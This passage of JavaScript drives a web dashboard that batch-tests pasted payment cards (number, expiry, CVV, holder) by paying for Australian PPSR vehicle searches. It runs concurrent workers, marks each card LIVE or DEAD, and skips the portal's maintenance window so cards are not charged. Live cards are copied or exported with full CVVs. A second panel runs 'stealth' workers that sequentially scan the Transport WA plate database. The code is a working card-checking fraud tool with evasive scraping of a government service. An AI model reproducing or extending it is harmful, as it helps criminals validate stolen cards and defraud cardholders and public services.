    const dbTabContents = document.querySelectorAll('.db-tab-content');

    dbTabBtns.forEach(btn => {
        btn.addEventListener('click', () => {
            haptic();
            dbTabBtns.forEach(b => {
                b.classList.remove('active');
                b.style.background = 'transparent';
                b.style.borderColor = 'transparent';
                b.style.color = 'var(--text-muted)';
            });
            btn.classList.add('active');
            btn.style.background = 'rgba(255,255,255,0.06)';
            btn.style.borderColor = 'var(--glass-border)';
            btn.style.color = 'var(--text-primary)';

            currentDbTab = btn.getAttribute('data-db-tab');
            dbTabContents.forEach(content => {
                if (content.id === `db-tab-${currentDbTab}`) {
                    content.style.display = 'block';
                } else {
                    content.style.display = 'none';
                }
            });

            fetchDatabaseLogs();
        });
    });

    if (dbFilterLive) {
        dbFilterLive.addEventListener('change', () => {
            haptic();
            fetchDatabaseLogs();
        });
    }

    if (btnClearHistory) {
        btnClearHistory.addEventListener('click', async () => {
            if (!confirm('Clear all search history?')) return;
            hapticHeavy();
            try {
                await fetch('/api/results/clear', { method: 'POST' });
                fetchDatabaseLogs();
                showToast('History cleared', '🗑️', 2500);
            } catch (e) { console.error(e); }
        });
    }

    const btnExportLiveCards = document.getElementById('btn-export-live-cards');
    if (btnExportLiveCards) {
        btnExportLiveCards.addEventListener('click', () => {
            haptic();
            if (!confirm('Export full live card details (PAN+CVV) to a download? This requires explicit confirmation.')) return;
            window.location.href = '/api/results/export-live?confirm=1';
        });
    }

    // ── CC Number Formatting ──
    const inputCardNumber = document.getElementById('input-card-number');
    if (inputCardNumber) {
        inputCardNumber.addEventListener('input', (e) => {
            let v = e.target.value.replace(/\s+/g,'').replace(/[^0-9]/g,'');
            let parts = [];
            for (let i = 0; i < v.length; i += 4) parts.push(v.substring(i, i+4));
            e.target.value = parts.join(' ');
        });
    }

    // ── Virtual Card Live Preview ──
    const vcNumber = document.getElementById('vc-number');
    const vcName = document.getElementById('vc-name');
    const vcExpiry = document.getElementById('vc-expiry');
    const vcCvv = document.getElementById('vc-cvv-text');
    const virtualCard = document.getElementById('virtual-card');
    const inputCvv = document.getElementById('input-cvv');

    if (inputCardNumber && vcNumber) {
        inputCardNumber.addEventListener('input', () => { vcNumber.textContent = inputCardNumber.value || '•••• •••• •••• ••••'; });
    }
    const inputCardHolder = document.getElementById('input-card-holder');
    if (inputCardHolder && vcName) {
        inputCardHolder.addEventListener('input', () => { vcName.textContent = inputCardHolder.value.toUpperCase() || 'YOUR NAME'; });
    }
    const inputExpiryMonth = document.getElementById('input-expiry-month');
    const inputExpiryYear = document.getElementById('input-expiry-year');
    if (inputExpiryMonth && inputExpiryYear && vcExpiry) {
        const updateExpiry = () => { vcExpiry.textContent = `${inputExpiryMonth.value||'MM'}/${inputExpiryYear.value||'YY'}`; };
        inputExpiryMonth.addEventListener('input', updateExpiry);
        inputExpiryYear.addEventListener('input', updateExpiry);
    }
    if (inputCvv && vcCvv && virtualCard) {
        inputCvv.addEventListener('focus', () => { virtualCard.classList.add('flipped'); vcCvv.textContent = inputCvv.value || '•••'; });
        inputCvv.addEventListener('blur', () => { virtualCard.classList.remove('flipped'); });
        inputCvv.addEventListener('input', () => { vcCvv.textContent = inputCvv.value || '•••'; });
    }

    // ── Batch Engine ──
    const btnSubmitBatch = document.getElementById('btn-submit-batch');
    const btnStopBatch = document.getElementById('btn-stop-batch');
    const btnCopyLiveBatch = document.getElementById('btn-copy-live-batch');
    const btnExportBatchCsv = document.getElementById('btn-export-batch-csv');
    const batchConcurrency = document.getElementById('batch-concurrency');
    const automationStatusCard = document.getElementById('automation-status-card');
    const loadedCardsCard = document.getElementById('loaded-cards-card');
    const searchProgressBox = document.getElementById('search-progress-box');
    const progressText = document.getElementById('batch-progress-text');
    const progressBarFill = document.getElementById('batch-progress-fill');
    const batchSpinner = document.getElementById('batch-spinner');
    const batchQueueBody = document.getElementById('batch-queue-body');
    const resultDetailsBox = document.getElementById('result-details-box');
    const statusBadgeVal = document.getElementById('status-badge-val');
    const resultTotalVal = document.getElementById('result-total-val');
    const resultSuccessVal = document.getElementById('result-success-val');
    const resultFailedVal = document.getElementById('result-failed-val');
    const btnResetBatch = document.getElementById('btn-reset-batch');

    function checkPpsrMaintenance() {
        const statusBadge = document.getElementById('ppsr-portal-status-badge');
        const statusText = document.getElementById('ppsr-portal-status-text');
        const statusDot = document.getElementById('ppsr-portal-status-dot');
        const alertBanner = document.getElementById('ppsr-maintenance-alert');

        let isMaintenance = false;
        try {
            const canberraDate = new Date(new Date().toLocaleString("en-US", { timeZone: "Australia/Sydney" }));
            const day = canberraDate.getDay(); // 3 = Wednesday
            const hour = canberraDate.getHours();
            if (day === 3 && hour >= 21 && hour <= 23) {
                isMaintenance = true;
            }
        } catch (_) {}

        if (isMaintenance) {
            if (statusBadge) {
                statusBadge.style.background = 'rgba(245, 158, 11, 0.15)';
                statusBadge.style.borderColor = 'rgba(245, 158, 11, 0.4)';
            }
            if (statusDot) statusDot.style.background = '#f59e0b';
            if (statusText) statusText.textContent = 'PPSR: Routine Maintenance (Offline)';
            if (alertBanner) alertBanner.style.display = 'block';
        } else {
            if (statusBadge) {
                statusBadge.style.background = 'rgba(16, 185, 129, 0.1)';
                statusBadge.style.borderColor = 'rgba(16, 185, 129, 0.3)';
            }
            if (statusDot) statusDot.style.background = '#10b981';
            if (statusText) statusText.textContent = 'PPSR Portal: Online';
            if (alertBanner) alertBanner.style.display = 'none';
        }
        return isMaintenance;
    }

    let batchAbortController = null;
    let batchStopped = false;
    let currentBatchResults = [];

    async function runBatch(queue) {
        const isMaintenanceNow = checkPpsrMaintenance();
        if (loadedCardsCard) loadedCardsCard.classList.add('hidden');
        if (automationStatusCard) automationStatusCard.classList.remove('hidden');
        if (searchProgressBox) searchProgressBox.classList.remove('hidden');
        if (resultDetailsBox) resultDetailsBox.classList.add('hidden');
        if (progressBarFill) progressBarFill.style.width = '0%';
        if (btnStopBatch) btnStopBatch.style.display = 'inline-block';
        if (btnSubmitBatch) btnSubmitBatch.disabled = true;
        if (batchSpinner) batchSpinner.style.display = 'block';

        batchStopped = false;
        batchAbortController = new AbortController();
        currentBatchResults = [];

        batchQueueBody.innerHTML = '';
        queue.forEach((item, i) => {
            const tr = document.createElement('tr');
            tr.id = `queue-row-${i}`;
            const maskedNum = item.card_number && item.card_number.length >= 4
                ? `•••• ${item.card_number.slice(-4)}`
                : item.card_number;
            tr.innerHTML = `<td class="code" style="font-size:0.75rem;">${maskedNum} | ${item.expiry_month}/${item.expiry_year}</td><td class="code" id="queue-vin-${i}">${item.vin || '<em class="text-muted">Auto</em>'}</td><td id="queue-status-${i}"><span class="badge">PENDING</span></td><td id="queue-details-${i}" class="text-muted">Queued</td><td id="queue-screenshot-${i}" style="text-align:center;">—</td>`;
            batchQueueBody.appendChild(tr);
        });

        let success = 0, failed = 0, processed = 0, maintenanceHalted = false;
        const total = queue.length;
        let nextIdx = 0;

        async function worker() {
            while (nextIdx < total && !batchStopped) {
                const i = nextIdx++;
                const card = queue[i];
                const row = document.getElementById(`queue-row-${i}`);
                const statusCell = document.getElementById(`queue-status-${i}`);
                const detailsCell = document.getElementById(`queue-details-${i}`);
                const vinCell = document.getElementById(`queue-vin-${i}`);

                if (batchStopped) {
                    if (statusCell) statusCell.innerHTML = '<span class="badge">SKIPPED</span>';
                    if (detailsCell) detailsCell.textContent = maintenanceHalted ? 'Skipped (Gov Portal Offline)' : 'Batch stopped';
                    continue;
                }

                if (row) row.className = 'running';
                if (statusCell) statusCell.innerHTML = '<span class="badge badge-running">⏳ RUNNING</span>';
                if (detailsCell) detailsCell.textContent = 'Contacting PPSR…';
                if (progressText) progressText.textContent = `Processing: ${processed} / ${total}`;

                try {
                    const res = await fetch('/api/search', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({
                            vin: card.vin,
                            email: card.email,
                            card_holder: card.card_holder,
                            card_number: card.card_number,
                            expiry_month: card.expiry_month,
                            expiry_year: card.expiry_year,
                            csc: card.csc
                        }),
                        signal: batchAbortController.signal
                    });

                    if (!res.ok) {
                        const errData = await res.json().catch(() => ({}));
                        throw new Error(errData.error || `HTTP ${res.status}`);
                    }
                    const data = await res.json();
                    currentBatchResults.push({ card, data, success: data.success, error: data.error });

                    if (data.success) {
                        if (row) row.className = 'live';
                        if (statusCell) statusCell.innerHTML = '<span class="badge badge-live">LIVE</span>';
                        if (vinCell) vinCell.textContent = data.vin;
                        const c = Array.isArray(data.interests) ? data.interests.length : 0;
                        let s = c > 0 ? `🚨 ${c} interest(s)` : '✅ Clean';
                        if (data.stolen) s += ' | Stolen';
                        if (data.written_off) s += ' | W/O';
                        if (detailsCell) detailsCell.innerHTML = `<strong>${s}</strong>`;
                        success++;
                        if (data.screenshot) {
                            const sc = document.getElementById(`queue-screenshot-${i}`);
                            if (sc) sc.innerHTML = `<a href="/screenshots/${data.screenshot}" target="_blank" style="text-decoration:none;font-size:1.1rem;" title="View Screenshot">📸</a>`;
                        }
                    } else {
                        const errStr = data.error || 'Unknown';
                        const isMaintenance = errStr.toLowerCase().includes('maintenance');

                        if (isMaintenance) {
                            maintenanceHalted = true;
                            batchStopped = true;
                            if (row) row.className = '';
                            if (statusCell) statusCell.innerHTML = '<span class="badge" style="background:rgba(245,158,11,0.2);color:#f59e0b;border:1px solid rgba(245,158,11,0.5);">PORTAL OFFLINE</span>';
                            if (vinCell) vinCell.textContent = '—';
                            if (detailsCell) detailsCell.innerHTML = '<span style="color:#f59e0b;font-size:0.75rem;">Gov maintenance (Wed 9pm–12am) — Not charged</span>';

                            if (batchAbortController) {
                                try { batchAbortController.abort(); } catch (_) {}
                            }
                            showToast('PPSR portal is offline for routine maintenance until 12:00 AM AEST. Paused batch.', '⚠️', 6000);
                        } else {
                            if (row) row.className = 'dead';
                            if (statusCell) statusCell.innerHTML = '<span class="badge badge-dead">DEAD</span>';
                            if (vinCell) vinCell.textContent = data.vin || '—';
                            if (detailsCell) detailsCell.textContent = errStr;
                            failed++;
                        }

                        if (data.screenshot) {
                            const sc = document.getElementById(`queue-screenshot-${i}`);
                            if (sc) sc.innerHTML = `<a href="/screenshots/${data.screenshot}" target="_blank" style="text-decoration:none;font-size:1.1rem;" title="View Screenshot">📸</a>`;
                        }
                    }
                } catch (e) {
                    if (e.name === 'AbortError' || batchStopped) {
                        if (statusCell) statusCell.innerHTML = '<span class="badge">SKIPPED</span>';
                        if (detailsCell) detailsCell.textContent = maintenanceHalted ? 'Skipped (Gov Portal Offline)' : 'Batch stopped';
                    } else {
                        if (row) row.className = 'dead';
                        if (statusCell) statusCell.innerHTML = '<span class="badge badge-error">ERROR</span>';
                        if (detailsCell) detailsCell.textContent = e.message;
                        failed++;
                        currentBatchResults.push({ card, data: null, success: false, error: e.message });
                    }
                }
                processed++;
                if (progressText) progressText.textContent = `Processing: ${processed} / ${total}`;
                if (progressBarFill) progressBarFill.style.width = `${(processed / total) * 100}%`;
            }
        }

        const concurrency = parseInt(batchConcurrency?.value || '2', 10);
        const limit = Math.max(1, Math.min(concurrency, total));
        await Promise.all(Array.from({ length: limit }, () => worker()));

        for (let k = nextIdx; k < total; k++) {
            const sCell = document.getElementById(`queue-status-${k}`);
            const dCell = document.getElementById(`queue-details-${k}`);
            if (sCell && sCell.textContent === 'PENDING') sCell.innerHTML = '<span class="badge">SKIPPED</span>';
            if (dCell && dCell.textContent === 'Queued') dCell.textContent = maintenanceHalted ? 'Skipped (Gov Portal Offline)' : 'Batch stopped';
        }

        if (btnStopBatch) btnStopBatch.style.display = 'none';
        if (btnSubmitBatch) btnSubmitBatch.disabled = false;
        if (batchSpinner) batchSpinner.style.display = 'none';

        if (progressBarFill) progressBarFill.style.width = '100%';
        if (progressText) {
            if (maintenanceHalted) {
                progressText.innerHTML = '<span style="color:#f59e0b;">Paused: Australian Gov PPSR Portal Offline (Wed 9pm–12am)</span>';
            } else if (batchStopped) {
                progressText.textContent = `Stopped: ${processed} / ${total} processed`;
            } else {
                progressText.textContent = `Complete: ${total} processed`;
            }
        }
        hapticHeavy();

        setTimeout(() => {
            if (searchProgressBox) searchProgressBox.classList.add('hidden');
            if (resultDetailsBox) resultDetailsBox.classList.remove('hidden');
            if (resultTotalVal) resultTotalVal.textContent = processed;
            if (resultSuccessVal) resultSuccessVal.textContent = success;
            if (resultFailedVal) {
                if (maintenanceHalted) {
                    resultFailedVal.innerHTML = `<span style="color:#f59e0b;">0 (Portal Offline)</span>`;
                } else {
                    resultFailedVal.textContent = failed;
                }
            }
            if (statusBadgeVal) {
                if (maintenanceHalted) {
                    statusBadgeVal.textContent = 'GOV PORTAL OFFLINE';
                    statusBadgeVal.className = 'status-badge';
                    statusBadgeVal.style.background = 'rgba(245, 158, 11, 0.2)';
                    statusBadgeVal.style.color = '#f59e0b';
                    statusBadgeVal.style.border = '1px solid rgba(245, 158, 11, 0.5)';
                } else if (batchStopped) {
                    statusBadgeVal.textContent = 'STOPPED';
                    statusBadgeVal.className = 'status-badge error';
                } else if (success > 0 && failed === 0) {
                    statusBadgeVal.textContent = 'ALL LIVE';
                    statusBadgeVal.className = 'status-badge live';
                } else if (success > 0) {
                    statusBadgeVal.textContent = 'MIXED';
                    statusBadgeVal.className = 'status-badge error';
                } else {
                    statusBadgeVal.textContent = 'ALL DEAD';
                    statusBadgeVal.className = 'status-badge dead';
                }
            }
            fetchDatabaseLogs();
        }, 800);
    }

    if (btnStopBatch) {
        btnStopBatch.addEventListener('click', () => {
            batchStopped = true;
            if (batchAbortController) {
                try { batchAbortController.abort(); } catch (_) {}
            }
            showToast('Stopping batch queue...', '🛑', 2000);
            if (btnStopBatch) btnStopBatch.style.display = 'none';
        });
    }

    if (btnCopyLiveBatch) {
        btnCopyLiveBatch.addEventListener('click', () => {
            const liveCards = currentBatchResults
                .filter(r => r.success && r.card)
                .map(r => `${r.card.card_number}|${r.card.expiry_month}/${r.card.expiry_year}|${r.card.csc}`);
            if (liveCards.length === 0) {
                showToast('No live cards in this batch', 'ℹ️', 2500);
                return;
            }
            navigator.clipboard.writeText(liveCards.join('\n')).then(() => {
                showToast(`Copied ${liveCards.length} live card(s)`, '📋', 2500);
            }).catch(() => {
                showToast('Failed to copy to clipboard', '⚠️', 2500);
            });
        });
    }

    if (btnExportBatchCsv) {
        btnExportBatchCsv.addEventListener('click', () => {
            if (currentBatchResults.length === 0) {
                showToast('No results to export', 'ℹ️', 2500);
                return;
            }
            const headers = ['Card Number', 'Expiry', 'CVV', 'Cardholder', 'VIN', 'Status', 'Interests', 'Stolen', 'Written Off', 'Error'];
            const rows = currentBatchResults.map(r => {
                const c = r.card || {};
                const d = r.data || {};
                const status = r.success ? 'LIVE' : 'DEAD';
                const interestsCount = Array.isArray(d.interests) ? d.interests.length : 0;
                return [
                    `"${c.card_number || ''}"`,
                    `"${c.expiry_month || ''}/${c.expiry_year || ''}"`,
                    `"${c.csc || ''}"`,
                    `"${c.card_holder || ''}"`,
                    `"${d.vin || ''}"`,
                    `"${status}"`,
                    interestsCount,
                    d.stolen ? 'YES' : 'NO',
                    d.written_off ? 'YES' : 'NO',
                    `"${(d.error || r.error || '').replace(/"/g, '""')}"`
                ].join(',');
            });
            const csvContent = 'data:text/csv;charset=utf-8,' + encodeURIComponent([headers.join(','), ...rows].join('\n'));
            const downloadAnchor = document.createElement('a');
            downloadAnchor.setAttribute('href', csvContent);
            downloadAnchor.setAttribute('download', `ppsr_batch_results_${new Date().toISOString().slice(0, 10)}.csv`);
            document.body.appendChild(downloadAnchor);
            downloadAnchor.click();
            downloadAnchor.remove();
            showToast('Batch CSV exported', '📥', 2500);
        });
    }

    if (inputBatchCards) {
        inputBatchCards.addEventListener('paste', () => {
            setTimeout(() => {
                const cards = extractCardsFromText(inputBatchCards.value);
                if (cards.length > 0) {
                    inputBatchCards.value = cards.map(c => `${c.card_number}|${c.expiry_month}/${c.expiry_year}|${c.cvv} ${c.cardholder_name}`).join('\n');
                    showToast(`Extracted ${cards.length} batch card(s)`, '💳', 2000);
                    clearFieldError('batch-cards');
                }
            }, 0);
        });
    }

    if (btnSubmitBatch) {
        btnSubmitBatch.addEventListener('click', () => {
            clearAllErrors();
            const text = inputBatchCards ? inputBatchCards.value.trim() : '';
            if (!text) { showFieldError('batch-cards', 'Paste credentials first.'); return; }

            const cards = extractCardsFromText(text);
            if (cards.length === 0) { showFieldError('batch-cards', 'No valid cards found in lines.'); return; }

            const queue = cards.map(c => ({
                card_number: c.card_number,
                expiry_month: c.expiry_month,
                expiry_year: c.expiry_year,
                csc: c.cvv,
                card_holder: c.cardholder_name,
                vin: null,
                email: null
            }));

            hapticHeavy();
            runBatch(queue);
        });
    }

    if (btnResetBatch) {
        btnResetBatch.addEventListener('click', () => {
            haptic();
            if (loadedCardsCard) loadedCardsCard.classList.remove('hidden');
            if (automationStatusCard) automationStatusCard.classList.add('hidden');
            if (inputBatchCards) inputBatchCards.value = '';
            clearAllErrors();
        });
    }

    // ── Rego Finder ──
    const btnRegoStart = document.getElementById('btn-rego-start');
    const btnRegoStop = document.getElementById('btn-rego-stop');
    const regoStatusText = document.getElementById('rego-status-text');
    const regoHitsText = document.getElementById('rego-hits-text');
    const regoDelayText = document.getElementById('rego-delay-text');
    const regoWorkersBody = document.getElementById('rego-workers-body');
    const regoHitsBody = document.getElementById('rego-hits-body');
    const regoPlatesChecked = document.getElementById('rego-plates-checked');
    const regoRate = document.getElementById('rego-rate');
    const regoElapsed = document.getElementById('rego-elapsed');
    const regoCurrentPlate = document.getElementById('rego-current-plate');
    const regoCurrentPlateBar = document.getElementById('rego-current-plate-bar');
    const regoProgressBar = document.getElementById('rego-progress-bar');
    const regoProgressText = document.getElementById('rego-progress-text');
    const regoWorkersActive = document.getElementById('rego-workers-active');
    const regoLatency = document.getElementById('rego-latency');
    const regoEta = document.getElementById('rego-eta');
    const regoPendingQueue = document.getElementById('rego-pending-queue');
    const regoQueueCount = document.getElementById('rego-queue-count');
    const regoQueueContainer = document.getElementById('rego-queue-container');
    const regoQueueTableBody = document.getElementById('rego-queue-table-body');
    const btnRegoViewQueue = document.getElementById('btn-rego-view-queue');
    const btnRegoSendCheckout = document.getElementById('btn-rego-send-checkout');
    const btnRegoClearHits = document.getElementById('btn-rego-clear-hits');

    // Dynamic Run Process Elements
    const regoStatusPill = document.getElementById('rego-status-pill');
    const regoStatusBadgeText = document.getElementById('rego-status-badge-text');
    const regoSubphaseText = document.getElementById('rego-subphase-text');
    const regoLiveElapsed = document.getElementById('rego-live-elapsed');
    const regoLiveHits = document.getElementById('rego-live-hits');
    const regoWorkersGrid = document.getElementById('rego-workers-grid');
    const regoLogsBody = document.getElementById('rego-logs-body');
    const regoTermAutoscroll = document.getElementById('rego-term-autoscroll');
    const btnRegoClearTerm = document.getElementById('btn-rego-clear-term');
    const regoActivityBody = document.getElementById('rego-activity-body');
    const regoTabBadgeActivity = document.getElementById('rego-tab-badge-activity');

    // Pipeline steps
    const stepPool = document.getElementById('step-pool');
    const stepPoolDesc = document.getElementById('step-pool-desc');
    const stepCursor = document.getElementById('step-cursor');
    const stepCursorDesc = document.getElementById('step-cursor-desc');
    const stepQuery = document.getElementById('step-query');
    const stepQueryDesc = document.getElementById('step-query-desc');
    const stepEval = document.getElementById('step-eval');
    const stepEvalDesc = document.getElementById('step-eval-desc');
    const stepVault = document.getElementById('step-vault');
    const stepVaultDesc = document.getElementById('step-vault-desc');

    let regoQueueVisible = false;
    let regoPoll = null;

    // Multi-View Tab Switching for Plate Lookup
    const regoTabBtns = document.querySelectorAll('.rego-tab-btn');
    const regoPanes = {
        overview: document.getElementById('rego-pane-overview'),
        terminal: document.getElementById('rego-pane-terminal'),
        activity: document.getElementById('rego-pane-activity')
    };

    regoTabBtns.forEach(btn => {
        btn.addEventListener('click', () => {
            haptic();
            const tab = btn.getAttribute('data-rego-tab');
            regoTabBtns.forEach(b => b.classList.remove('active'));
            btn.classList.add('active');
            Object.keys(regoPanes).forEach(k => {
                if (regoPanes[k]) {
                    if (k === tab) regoPanes[k].classList.remove('hidden');
                    else regoPanes[k].classList.add('hidden');
                }
            });
            if (tab === 'terminal') {
                fetchRegoLogs();
            }
        });
    });

    if (btnRegoClearTerm) {
        btnRegoClearTerm.addEventListener('click', () => {
            haptic();
            if (regoLogsBody) regoLogsBody.innerHTML = '<div class="term-line text-muted">Terminal cleared. Waiting for runner output…</div>';
        });
    }

    async function fetchRegoLogs() {
        try {
            const res = await fetch('/api/rego/logs?lines=100');
            if (!res.ok) return;
            const data = await res.json();
            const logs = data.logs || [];
            if (regoLogsBody && logs.length > 0) {
                regoLogsBody.innerHTML = '';
                logs.forEach(line => {
                    const { color, prefix } = classifyLogLine(line);
                    appendTerminalLine(regoLogsBody, line, { color, prefix, tag: '[REGO]', tagColor: '#22d3ee' });
                });
                if (!regoTermAutoscroll || regoTermAutoscroll.checked) {
                    regoLogsBody.scrollTop = regoLogsBody.scrollHeight;
                }
            }
        } catch (e) {
            console.error('fetchRegoLogs error', e);
        }
    }
    window.fetchRegoLogs = fetchRegoLogs;

    function formatElapsed(seconds) {
        if (seconds < 60) return Math.floor(seconds) + 's';
        const m = Math.floor(seconds / 60);
        const s = Math.floor(seconds % 60);
        return m + 'm ' + s + 's';
    }

    function formatStopwatch(seconds) {
        const sec = Math.max(0, Math.floor(seconds || 0));
        const h = String(Math.floor(sec / 3600)).padStart(2, '0');
        const m = String(Math.floor((sec % 3600) / 60)).padStart(2, '0');
        const s = String(sec % 60).padStart(2, '0');
        return `${h}:${m}:${s}`;
    }

    async function pollRego() {
        try {
            const res = await fetch('/api/rego/status');
            const d = await res.json();
            const isRunning = Boolean(d.is_running);

            // Update Status Badge & Pill
            if (isRunning) {
                if (regoStatusText) {
                    regoStatusText.textContent = 'Running';
                    regoStatusText.style.color = 'var(--emerald)';
                }
                if (regoStatusPill) {
                    regoStatusPill.className = 'rego-status-badge status-running';
                }
                if (regoStatusBadgeText) regoStatusBadgeText.textContent = 'Running';
                if (btnRegoStart) btnRegoStart.disabled = true;
                if (btnRegoStop) btnRegoStop.disabled = false;
                if (!regoPoll) regoPoll = setInterval(pollRego, 1500);
            } else {
                if (regoStatusText) {
                    regoStatusText.textContent = 'Idle';
                    regoStatusText.style.color = 'var(--text-muted)';
                }
                if (regoStatusPill) {
                    regoStatusPill.className = 'rego-status-badge status-idle';
                }
                if (regoStatusBadgeText) regoStatusBadgeText.textContent = 'Idle';
                if (btnRegoStart) btnRegoStart.disabled = false;
                if (btnRegoStop) btnRegoStop.disabled = true;
                if (regoPoll) { clearInterval(regoPoll); regoPoll = null; }
            }

            // Stat pills
            if (regoHitsText) regoHitsText.textContent = d.hits_count || 0;
            if (regoDelayText) regoDelayText.textContent = parseFloat(d.current_delay || 3).toFixed(1) + 's';
            if (regoPlatesChecked) regoPlatesChecked.textContent = d.plates_checked || 0;
            if (regoRate) regoRate.textContent = (d.rate_per_min || 0) + '/min';
            if (regoElapsed) regoElapsed.textContent = formatElapsed(d.elapsed_seconds || 0);
            if (regoLatency) regoLatency.textContent = (d.avg_latency || 0).toFixed(1) + 's';
            if (regoPendingQueue) regoPendingQueue.textContent = d.pending_queue_size || 0;

            // Target registration & hero banner
            const currentPlate = d.current_plate || 'N/A';
            if (regoCurrentPlate) regoCurrentPlate.textContent = currentPlate;
            if (regoCurrentPlateBar) regoCurrentPlateBar.textContent = currentPlate;
            if (regoLiveElapsed) regoLiveElapsed.textContent = formatStopwatch(d.elapsed_seconds || 0);
            if (regoLiveHits) regoLiveHits.textContent = (d.hits_count || 0);

            // Active worker count calculation
            let activeCount = 0;
            let evaluatingCount = 0;
            if (d.workers) {
                Object.keys(d.workers).forEach(k => {
                    const w = d.workers[k];
                    if (w && w.status && w.status !== 'Idle' && w.status !== 'Offline' && w.status !== 'Stopped') {
                        activeCount++;
                    }
                    if (w && (w.phase === 'evaluating' || w.status === 'Checking...')) {
                        evaluatingCount++;
                    }
                });
            }
            if (regoWorkersActive) regoWorkersActive.textContent = `${activeCount}/${d.num_workers || 0} workers active`;

            // Dynamic Pipeline Stepper update
            if (isRunning) {
                if (regoSubphaseText) {
                    regoSubphaseText.textContent = `Scanning Transport WA database across ${activeCount} concurrent stealth threads (${parseFloat(d.current_delay || 3).toFixed(1)}s delay)`;
                }
                if (stepPool) {
                    stepPool.className = 'pipeline-step step-completed';
                    if (stepPoolDesc) stepPoolDesc.textContent = `${activeCount} online`;
                }
                if (stepCursor) {
                    stepCursor.className = 'pipeline-step step-completed';
                    if (stepCursorDesc) stepCursorDesc.textContent = currentPlate;
                }
                if (stepQuery) {
                    stepQuery.className = 'pipeline-step step-active';
                    if (stepQueryDesc) stepQueryDesc.textContent = `${d.rate_per_min || 0}/min rate`;
                }
                if (stepEval) {
                    stepEval.className = evaluatingCount > 0 ? 'pipeline-step step-active' : 'pipeline-step step-completed';
                    if (stepEvalDesc) stepEvalDesc.textContent = `${(d.avg_latency || 0).toFixed(1)}s latency`;
                }
                if (stepVault) {
                    stepVault.className = (d.hits_count > 0) ? 'pipeline-step step-completed' : 'pipeline-step';
                    if (stepVaultDesc) stepVaultDesc.textContent = `${d.hits_count || 0} hits queued`;
                }
            } else {
                if (regoSubphaseText) {
                    regoSubphaseText.textContent = d.plates_checked > 0 
                        ? `Scan stopped · ${d.plates_checked} plates evaluated · ${d.hits_count || 0} hits found` 
                        : 'Engine idle · Press Start to begin scan sequence';
                }
                if (stepPool) { stepPool.className = 'pipeline-step'; if (stepPoolDesc) stepPoolDesc.textContent = 'Stealth ready'; }
                if (stepCursor) { stepCursor.className = 'pipeline-step'; if (stepCursorDesc) stepCursorDesc.textContent = 'Sequential gen'; }
                if (stepQuery) { stepQuery.className = 'pipeline-step'; if (stepQueryDesc) stepQueryDesc.textContent = 'Wicket AJAX'; }
                if (stepEval) { stepEval.className = 'pipeline-step'; if (stepEvalDesc) stepEvalDesc.textContent = 'Payment check'; }
                if (stepVault) { stepVault.className = d.hits_count > 0 ? 'pipeline-step step-completed' : 'pipeline-step'; if (stepVaultDesc) stepVaultDesc.textContent = `${d.hits_count || 0} hits in vault`; }
            }

            // ETA calculation
            if (regoEta) {
                const eta = d.eta_seconds || 0;
                if (eta > 0 && isRunning) {
                    regoEta.textContent = formatElapsed(eta);
                } else if (d.plates_checked > 0) {
                    regoEta.textContent = 'Done';
                } else {
                    regoEta.textContent = '—';
                }
            }

            // Progress bar
            const progressPct = Math.min(100, ((d.plates_checked || 0) / 10000) * 100);
            if (regoProgressBar) {
                regoProgressBar.style.width = progressPct + '%';
                if (isRunning) regoProgressBar.classList.add('scanbeam');
                else regoProgressBar.classList.remove('scanbeam');
            }
            if (regoProgressText) {
                if (isRunning) {
                    regoProgressText.textContent = `${d.plates_checked || 0} plates scanned (${progressPct.toFixed(1)}%)`;
                } else if (d.plates_checked > 0) {
                    regoProgressText.textContent = `Scan stopped. ${d.plates_checked} plates total.`;
                } else {
                    regoProgressText.textContent = 'Idle';
                }
            }

            // Render Worker Grid and Table
            if (d.workers) {
                const workerKeys = Object.keys(d.workers);
                const n = workerKeys.length;

                // 1. Worker Grid Cards
                if (regoWorkersGrid) {
                    regoWorkersGrid.innerHTML = '';
                    for (let i = 0; i < n; i++) {
                        const w = d.workers[i] || { plate: 'N/A', status: 'Offline', progress: 0, checked: 0 };
                        const isWorkerActive = w.status && w.status !== 'Idle' && w.status !== 'Offline' && w.status !== 'Stopped';
                        const isHit = String(w.status || '').includes('HIT') || w.phase === 'hit';

                        let phaseBadge = `<span class="worker-card-phase" style="color:var(--text-muted);">Idle</span>`;
                        if (isHit) {
                            phaseBadge = `<span class="worker-card-phase text-emerald" style="background:rgba(46,204,113,0.15);font-weight:700;">🟢 HIT!</span>`;
                        } else if (w.phase === 'submitting') {
                            phaseBadge = `<span class="worker-card-phase" style="color:var(--cyan);background:rgba(34,211,238,0.12);">⚡ Submitting</span>`;
                        } else if (w.phase === 'evaluating') {
                            phaseBadge = `<span class="worker-card-phase text-amber" style="background:rgba(251,191,36,0.12);">🔍 Evaluating</span>`;
                        } else if (w.phase === 'loading' || w.status === 'Checking...') {
                            phaseBadge = `<span class="worker-card-phase text-accent" style="background:rgba(46,230,166,0.12);">🌐 Scanning</span>`;
                        } else if (w.phase === 'cooldown') {
                            phaseBadge = `<span class="worker-card-phase text-muted" style="background:rgba(255,255,255,0.04);">⏳ Cooldown</span>`;
                        } else if (w.status === 'Error') {
                            phaseBadge = `<span class="worker-card-phase text-rose" style="background:rgba(251,113,133,0.12);">❌ Error</span>`;
                        } else if (w.status === 'Checked') {
                            phaseBadge = `<span class="worker-card-phase text-muted">⚪ Checked</span>`;
                        }

                        const card = document.createElement('div');
                        card.className = `rego-worker-card ${isHit ? 'worker-hit' : isWorkerActive ? 'worker-active' : ''}`;
                        card.innerHTML = `
                            <div class="worker-card-header">
                                <span class="worker-card-id">W${i}</span>
                                <span class="worker-card-count">#${w.checked || 0}</span>
                            </div>
                            <div class="worker-card-plate">${w.plate || '—'}</div>
                            <div>${phaseBadge}</div>
                        `;
                        regoWorkersGrid.appendChild(card);
                    }
                }

                // 2. Worker Table Body
                if (regoWorkersBody) {
                    regoWorkersBody.innerHTML = '';
                    for (let i = 0; i < n; i++) {
                        const w = d.workers[i] || { plate: 'N/A', status: 'Offline', progress: 0, checked: 0 };
                        let sh = w.status || 'Idle';
                        if (sh.includes('HIT')) sh = '<span class="text-emerald" style="font-weight:700;">🟢 HIT!</span>';
                        else if (sh === 'Error') sh = '<span class="text-rose" style="font-weight:700;">Error</span>';
                        else if (sh === 'Checking...') sh = '<span class="text-accent">Checking…</span>';
                        else if (sh === 'Checked') sh = '<span style="color:var(--text-muted);">Checked</span>';
                        const checkedStr = w.checked ? `<span style="font-size:0.75rem;color:var(--text-muted);">#${w.checked}</span>` : '';
